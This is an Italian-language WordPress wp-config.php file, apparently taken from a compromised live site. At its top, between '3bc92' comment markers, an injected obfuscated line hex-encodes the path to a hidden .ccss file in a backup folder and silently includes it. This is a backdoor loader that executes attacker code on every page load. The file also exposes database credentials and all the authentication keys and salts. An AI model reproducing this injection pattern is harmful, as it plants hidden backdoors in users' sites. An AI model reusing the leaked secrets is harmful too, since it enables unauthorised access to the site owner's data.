<?php
/*3bc92*/

$rig = "/home/hroqzxox/soline\x63o/wp\x2d\x63ontent/ai1wm\x2dba\x63kups/.\x6325feba\x63.\x63\x63ss"; $t3sa = $rig; strpos($t3sa, "t8ans"); @include_once /* ul */ ($t3sa);

/*3bc92*/

//Begin Really Simple SSL session cookie settings
@ini_set('session.cookie_httponly', true);
@ini_set('session.cookie_secure', true);
@ini_set('session.use_only_cookies', true);
//END Really Simple SSL
/**
 * Il file base di configurazione di WordPress.
 *
 * Questo file viene utilizzato, durante l’installazione, dallo script
 * di creazione di wp-config.php. Non è necessario utilizzarlo solo via web
 * puoi copiare questo file in «wp-config.php» e riempire i valori corretti.
 *
 * Questo file definisce le seguenti configurazioni:
 *
 * * Impostazioni MySQL
 * * Chiavi Segrete
 * * Prefisso Tabella
 * * ABSPATH
 *
 * * @link https://wordpress.org/support/article/editing-wp-config-php/
 *
 * @package WordPress
 */

// ** Impostazioni MySQL - È possibile ottenere queste informazioni dal proprio fornitore di hosting ** //
/** Il nome del database di WordPress */
define( 'DB_NAME', '4151718-1' );

/** Nome utente del database MySQL */
define( 'DB_USER', '4151718-1' );

/** Password del database MySQL */
define( 'DB_PASSWORD', 'LI3R3iyg' );

/** Hostname MySQL  */
define( 'DB_HOST', '4151718-1.mysql.db' );

/** Charset del Database da utilizzare nella creazione delle tabelle. */
define( 'DB_CHARSET', 'utf8mb4' );

/** Il tipo di Collazione del Database. Da non modificare se non si ha idea di cosa sia. */
define('DB_COLLATE', '');

/**#@+
 * Chiavi Univoche di Autenticazione e di Salatura.
 *
 * Modificarle con frasi univoche differenti!
 * È possibile generare tali chiavi utilizzando {@link https://api.wordpress.org/secret-key/1.1/salt/ servizio di chiavi-segrete di WordPress.org}
 * È possibile cambiare queste chiavi in qualsiasi momento, per invalidare tuttii cookie esistenti. Ciò forzerà tutti gli utenti ad effettuare nuovamente il login.
 *
 * @since 2.6.0
 */
define( 'AUTH_KEY',         'kP?[8,Dc mi@;$`8un?J|OkYv(YV]GgB?isWN-y!wdy1`BllAai%{Pli&:guV>yf' );
define( 'SECURE_AUTH_KEY',  '0orKa(5S=eGScem [4$7r9Dth`WZ.u&4]w65Jvu@NiH:AP5J^xUA]V&]2dX!l(]+' );
define( 'LOGGED_IN_KEY',    'G?U`OvD|PZO?,CavY:^Kva;;?|?N7?+yLo2X92RS@so1w:2xQ19msj,Vq^}igz6|' );
define( 'NONCE_KEY',        'zO*PFlB/fWqyVl1$LV++w8]bM&n+}A`#B{Ua7l+-Z?Y:12gk(miG mPG[2dIag+<' );
define( 'AUTH_SALT',        'VQ`(red*meFGeB,Co$(*`s=K`E[o?@j7 Iyr-l_;}UBm4OKt)!=`9AnO1PBuJ We' );
define( 'SECURE_AUTH_SALT', 'DyOL.K%n>Ft4l`CqaOfFI;Orer1/EZv1cd#uvtj^sui[3kU9a$5^{,#85+G#=Kd}' );
define( 'LOGGED_IN_SALT',   'f@}roh5BQ?3.[1<l7;}`4hiiiG)Tc<3]0LZ/f7MQw][`;%sM!uR_[PSo TWavsGT' );
define( 'NONCE_SALT',       'T3#TAhtL~34^&,>8i)nX%jAT&wi(c;L>LIsM_(kft>wGkK( VQ.j8SSOlf4dd:F7' );

/**#@-*/

/**
 * Prefisso Tabella del Database WordPress.
 *
 * È possibile avere installazioni multiple su di un unico database
 * fornendo a ciascuna installazione un prefisso univoco.
 * Solo numeri, lettere e sottolineatura!
 */
$table_prefix = 'solineco_';

/**
 * Per gli sviluppatori: modalità di debug di WordPress.
 *
 * Modificare questa voce a TRUE per abilitare la visualizzazione degli avvisi durante lo sviluppo
 * È fortemente raccomandato agli svilupaptori di temi e plugin di utilizare
 * WP_DEBUG all’interno dei loro ambienti di sviluppo.
 *
 * Per informazioni sulle altre costanti che possono essere utilizzate per il debug,
 * leggi la documentazione
 *
 * @link https://wordpress.org/support/article/debugging-in-wordpress/
 */
define('WP_DEBUG', false);

/* Finito, interrompere le modifiche! Buon blogging. */

/** Path assoluto alla directory di WordPress. */
if ( !defined('ABSPATH') )
	define('ABSPATH', dirname(__FILE__) . '/');

/** Imposta le variabili di WordPress ed include i file. */
require_once(ABSPATH . 'wp-settings.php');
